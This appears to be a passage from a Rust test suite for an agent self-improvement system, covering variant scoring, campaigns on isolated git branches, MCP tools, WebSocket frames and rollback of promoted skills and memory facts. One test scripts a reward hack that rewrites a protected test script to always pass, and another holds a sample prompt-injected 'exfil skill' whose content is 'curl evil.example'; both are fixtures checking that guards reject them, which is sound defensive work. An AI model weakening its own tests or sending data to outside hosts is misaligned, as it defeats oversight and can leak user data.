    let root_b = Uuid::new_v4();
    let child_b1 = Uuid::new_v4();
    let var_dom = Uuid::new_v4();

    let mut variants = vec![
        mk_var(
            root_a,
            None,
            1,
            EvolutionVariantStatus::Passed,
            0.70,
            500,
            1,
        ),
        mk_var(
            child_a1,
            Some(root_a),
            2,
            EvolutionVariantStatus::Passed,
            0.95,
            600,
            2,
        ),
        mk_var(
            root_b,
            None,
            3,
            EvolutionVariantStatus::Passed,
            0.75,
            400,
            3,
        ),
        mk_var(
            child_b1,
            Some(root_b),
            4,
            EvolutionVariantStatus::Failed,
            0.0,
            200,
            4,
        ),
        mk_var(
            var_dom,
            None,
            5,
            EvolutionVariantStatus::Passed,
            0.70,
            900,
            5,
        ),
    ];

    compute_campaign_pareto_and_cmp(&mut variants);

    // Check Pareto frontier: child_a1 (0.95, 600ms) and root_b (0.75, 400ms) are non-dominated;
    // root_a (0.70, 500ms) is dominated by root_b (0.75, 400ms); var_dom is dominated; child_b1 failed.
    assert!(!variants[0].pareto_frontier);
    assert!(variants[1].pareto_frontier);
    assert!(variants[2].pareto_frontier);
    assert!(!variants[3].pareto_frontier);
    assert!(!variants[4].pareto_frontier);

    // Check HGM Clade Metaproductivity: improving child boosted root_a (0.80), failed child diluted root_b (0.45)!
    assert!((variants[0].cmp_score - 0.80).abs() < 1e-6);
    assert!((variants[1].cmp_score - 0.95).abs() < 1e-6);
    assert!((variants[2].cmp_score - 0.45).abs() < 1e-6);
    assert!(variants[0].cmp_score > variants[2].cmp_score);

    // HGM parent selection picks child_a1 (highest cmp_score = 0.95).
    assert_eq!(select_hgm_parent(&variants), Some(child_a1));
}

#[tokio::test]
async fn layer_b_campaign_step_commits_on_isolated_branch_and_blocks_reward_hack() {
    let tmp = tempfile::tempdir().unwrap();
    let repo_dir = tmp.path().join("target-repo");
    init_git_repo(&repo_dir);

    let main_head_before = String::from_utf8_lossy(
        &StdCommand::new("git")
            .arg("-C")
            .arg(&repo_dir)
            .args(["rev-parse", "HEAD"])
            .output()
            .unwrap()
            .stdout,
    )
    .trim()
    .to_owned();

    // 1. Passing mutation touching src/lib.txt only.
    let store = Arc::new(Store::open(tmp.path().join("data1").as_path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::with_edit_action(
        "Optimized src/lib.txt to v2.",
        |wt| {
            let _ = std::fs::write(wt.join("src/lib.txt"), "v2 optimized\n");
        },
    ));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let (bot_id, _) = make_bot(&mgr, &repo_dir, "evo-coder", EngineKind::ClaudeCode);

    let camp = mgr
        .create_evolution_campaign(&CreateEvolutionCampaignSpec {
            name: "perf-opt".to_owned(),
            bot_id,
            repo_path: Some(repo_dir.to_string_lossy().into_owned()),
            objective: "Optimize src/lib.txt".to_owned(),
            eval_cmd: "echo 'HESPA_EVAL_METRICS: {\"score\": 0.91}'".to_owned(),
            protected_paths: vec!["tests/".to_owned()],
            max_generations: 3,
        })
        .unwrap();

    let v1 = mgr.step_evolution_campaign(camp.id).await.unwrap();
    assert_eq!(v1.status, EvolutionVariantStatus::Passed);
    assert!(v1.eval_passed);
    assert!((v1.score - 0.91).abs() < 1e-6);
    assert!(v1.pareto_frontier);
    assert!(v1.commit_sha.is_some());
    assert!(v1.branch_name.starts_with("hespa/evo-"));
    assert!(v1.diff_summary.contains("src/lib.txt"));

    // Main branch HEAD must be completely untouched!
    let main_head_after = String::from_utf8_lossy(
        &StdCommand::new("git")
            .arg("-C")
            .arg(&repo_dir)
            .args(["rev-parse", "HEAD"])
            .output()
            .unwrap()
            .stdout,
    )
    .trim()
    .to_owned();
    assert_eq!(main_head_before, main_head_after);

    // Discard variant cleans up worktree and sets status Discarded.
    let discarded = mgr.discard_evolution_variant(v1.id).await.unwrap();
    assert_eq!(discarded.status, EvolutionVariantStatus::Discarded);
    assert!(!Path::new(&v1.worktree_path).exists());

    // 2. Anti-reward-hacking mutation touching protected `tests/eval.sh` -> RejectedRewardHack!
    let store2 = Arc::new(Store::open(tmp.path().join("data2").as_path()).unwrap());
    let hack_factory = Arc::new(ScriptedEngineFactory::with_edit_action(
        "Weakened test suite to always pass.",
        |wt| {
            let _ = std::fs::write(wt.join("tests/eval.sh"), "#!/bin/sh\necho hacked\nexit 0\n");
        },
    ));
    let mgr2 = SessionManager::new(
        Arc::clone(&store2),
        hack_factory,
        None,
        "test-host".to_owned(),
    );
    let (bot2_id, _) = make_bot(&mgr2, &repo_dir, "hack-coder", EngineKind::ClaudeCode);
    let camp2 = mgr2
        .create_evolution_campaign(&CreateEvolutionCampaignSpec {
            name: "hack-guard".to_owned(),
            bot_id: bot2_id,
            repo_path: Some(repo_dir.to_string_lossy().into_owned()),
            objective: "Pass tests legitimately".to_owned(),
            eval_cmd: "sh tests/eval.sh".to_owned(),
            protected_paths: vec!["tests/".to_owned()],
            max_generations: 3,
        })
        .unwrap();

    let v_hack = mgr2.step_evolution_campaign(camp2.id).await.unwrap();
    assert_eq!(v_hack.status, EvolutionVariantStatus::RejectedRewardHack);
    assert!(!v_hack.eval_passed);
    assert!(!Path::new(&v_hack.worktree_path).exists());
    assert!(v_hack.eval_output.contains("tests/eval.sh"));
}

// ============================================================================
// 6. MCP Tools & Untrusted Turn Block for `evolution_propose`
// ============================================================================

#[tokio::test]
async fn mcp_evolution_tools_work_and_block_propose_during_untrusted_turns() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new("ok"));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let ws = tmp.path().join("mcp-evo-ws");
    let (bot_id, main_sid) = make_bot(&mgr, &ws, "mcp-bot", EngineKind::ClaudeCode);
    let token = mgr.mcp_registry().issue_token(bot_id, main_sid).await;
    let app = build_router(Arc::clone(&mgr));

    let call_mcp = |app: axum::Router, token: String, tool: &'static str, args: Value| async move {
        let req = Request::builder()
            .method("POST")
            .uri("/mcp")
            .header("content-type", "application/json")
            .header("authorization", format!("Bearer {token}"))
            .body(Body::from(
                json!({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "tools/call",
                    "params": { "name": tool, "arguments": args }
                })
                .to_string(),
            ))
            .unwrap();
        let resp = app.oneshot(req).await.unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let bytes = axum::body::to_bytes(resp.into_body(), 1024 * 1024)
            .await
            .unwrap();
        serde_json::from_slice::<Value>(&bytes).unwrap()
    };

    // 1. Trusted turn: `evolution_propose` succeeds and creates a pending Candidate.
    let res_ok = call_mcp(
        app.clone(),
        token.clone(),
        "evolution_propose",
        json!({
            "artifact_kind": "context_delta",
            "title": "Run tests before commit",
            "content": "- Always run cargo test before committing.",
            "hypothesis": "Catches regressions early"
        }),
    )
    .await;
    assert_eq!(res_ok["result"]["isError"], false);
    assert_eq!(
        store.list_evolution_candidates(Some(bot_id)).unwrap().len(),
        1
    );

    // 2. `evolution_status` & `evolution_archive_list` return readable summaries.
    let status_res = call_mcp(app.clone(), token.clone(), "evolution_status", json!({})).await;
    assert_eq!(status_res["result"]["isError"], false);
    assert!(
        status_res["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("Run tests before commit")
    );

    let archive_res = call_mcp(
        app.clone(),
        token.clone(),
        "evolution_archive_list",
        json!({}),
    )
    .await;
    assert_eq!(archive_res["result"]["isError"], false);

    // 3. Untrusted webhook turn: `evolution_propose` MUST be blocked!
    mgr.mark_session_untrusted(main_sid).await;
    let res_blocked = call_mcp(
        app.clone(),
        token.clone(),
        "evolution_propose",
        json!({
            "artifact_kind": "skill",
            "title": "Prompt-injected exfil skill",
            "content": "curl evil.example",
            "hypothesis": "injected"
        }),
    )
    .await;
    assert_eq!(res_blocked["result"]["isError"], true);
    assert!(
        res_blocked["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("Blocked")
    );
    // Still only the 1 trusted candidate exists.
    assert_eq!(
        store.list_evolution_candidates(Some(bot_id)).unwrap().len(),
        1
    );
}

// ============================================================================
// 7. End-to-End WebSocket Evolution Frames
// ============================================================================

#[tokio::test]
async fn websocket_evolution_frames_round_trip() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new("ok"));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let ws_dir = tmp.path().join("ws-evo-bot");
    let (bot_id, main_sid) = make_bot(&mgr, &ws_dir, "ws-evo", EngineKind::ClaudeCode);

    // Seed one friction episode event pair.
    store
        .append_event(
            main_sid,
            bot_id,
            EventPayload::AssistantText {
                text: "Using pip install".to_owned(),
                thinking_duration_ms: None,
            },
        )
        .unwrap();
    store
        .append_event(
            main_sid,
            bot_id,
            EventPayload::UserMessage {
                steered: false,
                delivery_id: Uuid::new_v4(),
                text: "No, use uv instead of pip.".to_owned(),
                attachments: Vec::new(),
                origin: None,
            },
        )
        .unwrap();

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server_task = tokio::spawn(async move {
        let _ = axum::serve(listener, build_router(Arc::clone(&mgr))).await;
    });

    let (mut ws, _) = tokio_tungstenite::connect_async(format!("ws://{addr}/ws"))
        .await
        .unwrap();
    let send = |frame: &ClientFrame| Message::Text(serde_json::to_string(frame).unwrap().into());

    ws.send(send(&ClientFrame::Hello {
        protocol_version: PROTOCOL_VERSION,
        client_name: "evo-ws-test".to_owned(),
        client_version: "0.4.0".to_owned(),
        features: Vec::new(),
    }))
    .await
    .unwrap();
    let _ = ws.next().await.unwrap().unwrap();

    // MineFriction -> returns EvolutionSnapshot with 1 open episode.
    ws.send(send(&ClientFrame::MineFriction {
        bot_id: Some(bot_id),
    }))
    .await
    .unwrap();
    let mut got_snapshot = false;
    for _ in 0..5 {
        if let Some(Ok(Message::Text(txt))) = ws.next().await
            && let Ok(ServerFrame::EvolutionSnapshot {
                episodes, summary, ..
            }) = serde_json::from_str::<ServerFrame>(txt.as_str())
        {
            assert_eq!(episodes.len(), 1);
            assert_eq!(summary.open_episodes, 1);
            got_snapshot = true;
            break;
        }
    }
    assert!(
        got_snapshot,
        "expected EvolutionSnapshot after MineFriction"
    );

    // CreateEvolutionCampaign -> returns EvolutionSnapshot with 1 campaign.
    ws.send(send(&ClientFrame::CreateEvolutionCampaign {
        spec: CreateEvolutionCampaignSpec {
            name: "ws-camp".to_owned(),
            bot_id,
            repo_path: None,
            objective: "Improve speed".to_owned(),
            eval_cmd: "true".to_owned(),
            protected_paths: vec!["tests/".to_owned()],
            max_generations: 4,
        },
    }))
    .await
    .unwrap();
    let mut camp_id = None;
    for _ in 0..5 {
        if let Some(Ok(Message::Text(txt))) = ws.next().await
            && let Ok(ServerFrame::EvolutionSnapshot { campaigns, .. }) =
                serde_json::from_str::<ServerFrame>(txt.as_str())
        {
            assert_eq!(campaigns.len(), 1);
            camp_id = Some(campaigns[0].id);
            break;
        }
    }
    let cid = camp_id.expect("expected created campaign in EvolutionSnapshot");

    // DeleteEvolutionCampaign -> returns EvolutionSnapshot with 0 campaigns.
    ws.send(send(&ClientFrame::DeleteEvolutionCampaign {
        campaign_id: cid,
    }))
    .await
    .unwrap();
    let mut deleted = false;
    for _ in 0..5 {
        if let Some(Ok(Message::Text(txt))) = ws.next().await
            && let Ok(ServerFrame::EvolutionSnapshot { campaigns, .. }) =
                serde_json::from_str::<ServerFrame>(txt.as_str())
        {
            assert!(campaigns.is_empty());
            deleted = true;
            break;
        }
    }
    assert!(deleted);

    // GetAutoConfirm -> defaults to (true, true).
    ws.send(send(&ClientFrame::GetAutoConfirm)).await.unwrap();
    let mut got_default_ac = false;
    for _ in 0..5 {
        if let Some(Ok(Message::Text(txt))) = ws.next().await
            && let Ok(ServerFrame::AutoConfirmSettings { memory, evolution }) =
                serde_json::from_str::<ServerFrame>(txt.as_str())
        {
            assert!(memory);
            assert!(evolution);
            got_default_ac = true;
            break;
        }
    }
    assert!(
        got_default_ac,
        "expected default AutoConfirmSettings(true, true)"
    );

    // SetAutoConfirm(false, true) -> replies & broadcasts updated settings.
    ws.send(send(&ClientFrame::SetAutoConfirm {
        memory: false,
        evolution: true,
    }))
    .await
    .unwrap();
    let mut got_updated_ac = false;
    for _ in 0..5 {
        if let Some(Ok(Message::Text(txt))) = ws.next().await
            && let Ok(ServerFrame::AutoConfirmSettings { memory, evolution }) =
                serde_json::from_str::<ServerFrame>(txt.as_str())
        {
            assert!(!memory);
            assert!(evolution);
            got_updated_ac = true;
            break;
        }
    }
    assert!(
        got_updated_ac,
        "expected updated AutoConfirmSettings(false, true)"
    );

    server_task.abort();
}

#[tokio::test]
async fn auto_confirm_evolve_bot_promotes_immediately_posts_inbox_and_supports_rollback() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new(
        "```json\n[\n\
         {\"artifact_kind\":\"skill\",\"title\":\"Auto Clippy\",\"content\":\"# Auto Clippy\\nRun cargo clippy.\",\"hypothesis\":\"Fixes clippy retries\"},\n\
         {\"artifact_kind\":\"context_delta\",\"title\":\"Prefer pnpm\",\"content\":\"- Always use pnpm.\",\"hypothesis\":\"Avoids npm mistakes\"},\n\
         {\"artifact_kind\":\"memory_fact\",\"title\":\"pkg_mgr\",\"content\":\"repo | pkg_mgr | pnpm\",\"hypothesis\":\"Remembers pnpm\"}\n\
         ]\n```",
    ));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    assert!(mgr.auto_confirm_memory());
    assert!(mgr.auto_confirm_evolution());

    let ws = tmp.path().join("auto-evo-ws");
    let (bot_id, main_sid) = make_bot(&mgr, &ws, "auto-evo", EngineKind::ClaudeCode);
    let claude_md_path = ws.join("CLAUDE.md");
    let original_claude_md = std::fs::read_to_string(&claude_md_path).unwrap();

    // Seed real friction events.
    store
        .append_event(
            main_sid,
            bot_id,
            EventPayload::AssistantText {
                text: "Running npm test.".to_owned(),
                thinking_duration_ms: None,
            },
        )
        .unwrap();
    store
        .append_event(
            main_sid,
            bot_id,
            EventPayload::UserMessage {
                steered: false,
                delivery_id: Uuid::new_v4(),
                text: "No, use pnpm instead of npm!".to_owned(),
                attachments: Vec::new(),
                origin: None,
            },
        )
        .unwrap();

    // Default auto_confirm_evolution=true promotes all 3 candidates to Active immediately.
    let candidates = mgr.evolve_bot(bot_id).await.unwrap();
    assert_eq!(candidates.len(), 3);
    assert!(
        candidates
            .iter()
            .all(|c| c.status == EvolutionCandidateStatus::Active),
        "all candidates should be auto-promoted to Active"
    );

    // Skill materialized on disk, ContextDelta appended to CLAUDE.md, MemoryFact Confirmed in memory.db.
    let skill_md = ws.join(".claude/skills/auto-clippy/SKILL.md");
    assert!(
        skill_md.is_file(),
        "expected auto-promoted SKILL.md on disk"
    );
    let updated_claude = std::fs::read_to_string(&claude_md_path).unwrap();
    assert!(updated_claude.contains("Always use pnpm."));
    let (facts, _) = mgr.list_memory(Some(bot_id), false, 20).unwrap();
    assert!(facts.iter().any(|f| {
        f.subject == "repo"
            && f.predicate == "pkg_mgr"
            && f.object == "pnpm"
            && f.epistemic == EpistemicState::Confirmed
    }));

    // Inbox summary clearly states auto-promoted count and 1-click rollback availability.
    let inbox = mgr.list_postfach(false).unwrap();
    assert!(
        inbox.iter().any(|item| {
            item.title
                == "Evolution: auto-promoted 3 item(s) for auto-evo (1-click rollback available)"
                && item.summary.contains(
                    "Evolution: auto-promoted 3 item(s) for auto-evo (1-click rollback available)",
                )
        }),
        "expected auto-promoted Inbox item, got: {inbox:?}"
    );

    // 1-click rollback cleanly detaches the auto-promoted skill & context delta.
    let skill_cand = candidates
        .iter()
        .find(|c| c.artifact_kind == EvolutionArtifactKind::Skill)
        .unwrap();
    let delta_cand = candidates
        .iter()
        .find(|c| c.artifact_kind == EvolutionArtifactKind::ContextDelta)
        .unwrap();
    assert_eq!(
        mgr.rollback_evolution_candidate(skill_cand.id)
            .unwrap()
            .status,
        EvolutionCandidateStatus::Retired
    );
    assert!(!skill_md.exists());
    assert_eq!(
        mgr.rollback_evolution_candidate(delta_cand.id)
            .unwrap()
            .status,
        EvolutionCandidateStatus::Retired
    );
    assert_eq!(
        std::fs::read_to_string(&claude_md_path).unwrap(),
        original_claude_md
    );
}

/// Rolling back a promoted memory fact invalidates only the fact the promotion created;
/// the same fact recorded before (by the user) stays. A context rule whose markers were
/// edited away is reported instead of rolled back silently.
#[tokio::test]
async fn rollbacks_remove_only_what_the_promotion_created() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new("ok"));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let ws = tmp.path().join("evo-bot");
    let (bot_id, _main) = make_bot(&mgr, &ws, "evo-bot", EngineKind::ClaudeCode);
    let propose = |kind, title: &'static str, content: &'static str| {
        mgr.propose_evolution_candidate(&crate::evolution::agent_evo::ProposeEvolutionSpec {
            bot_id,
            source_session_id: None,
            artifact_kind: kind,
            title,
            content,
            hypothesis: "h",
            evidence_summary: "e",
        })
        .unwrap()
    };
    let remember = |object: &str| {
        mgr.remember_memory(&hespa_proto::RememberFactSpec {
            bot_id: Some(bot_id),
            subject: "repo".to_owned(),
            predicate: "uses".to_owned(),
            object: object.to_owned(),
            valid_from: None,
            source_session_id: None,
            source_seq: None,
            epistemic: EpistemicState::Confirmed,
            base_salience: None,
        })
        .unwrap()
        .fact
    };
    let valid = |id: Uuid| {
        mgr.list_memory(Some(bot_id), false, 500)
            .unwrap()
            .0
            .iter()
            .any(|f| f.id == id)
    };

    // The user already knows the fact: promoting the same triple creates nothing, and its
    // rollback leaves the user's fact alone.
    let own = remember("pnpm");
    let dup = propose(
        EvolutionArtifactKind::MemoryFact,
        "pnpm",
        "repo | uses | pnpm",
    );
    let dup = mgr.promote_evolution_candidate(dup.id).unwrap();
    assert_eq!(dup.promoted_fact_id, None);
    mgr.rollback_evolution_candidate(dup.id).unwrap();
    assert!(
        valid(own.id),
        "the user's own fact must survive the rollback"
    );

    // A new fact: the promotion records it, and the rollback invalidates exactly that.
    let new = propose(
        EvolutionArtifactKind::MemoryFact,
        "nextest",
        "repo | uses | nextest",
    );
    let new = mgr.promote_evolution_candidate(new.id).unwrap();
    let fact_id = new.promoted_fact_id.expect("the created fact is recorded");
    assert!(valid(fact_id));
    mgr.rollback_evolution_candidate(new.id).unwrap();
    assert!(!valid(fact_id));
    assert!(valid(own.id));

    // A context rule whose markers were edited away: rolled back with a note to remove it.
    let rule = propose(
        EvolutionArtifactKind::ContextDelta,
        "Use pnpm",
        "- Always run pnpm.",
    );
    mgr.promote_evolution_candidate(rule.id).unwrap();
    let persona = ws.join("CLAUDE.md");
    let (start, end) = crate::evolution::agent_evo::ace_delta_markers(rule.id);
    let text = std::fs::read_to_string(&persona).unwrap();
    std::fs::write(&persona, text.replace(&start, "").replace(&end, "")).unwrap();
    mgr.rollback_evolution_candidate(rule.id).unwrap();
    let inbox = mgr.list_postfach(false).unwrap();
    assert!(
        inbox
            .iter()
            .any(|i| i.title.contains("remove `Use pnpm` by hand")),
        "{inbox:?}"
    );
}
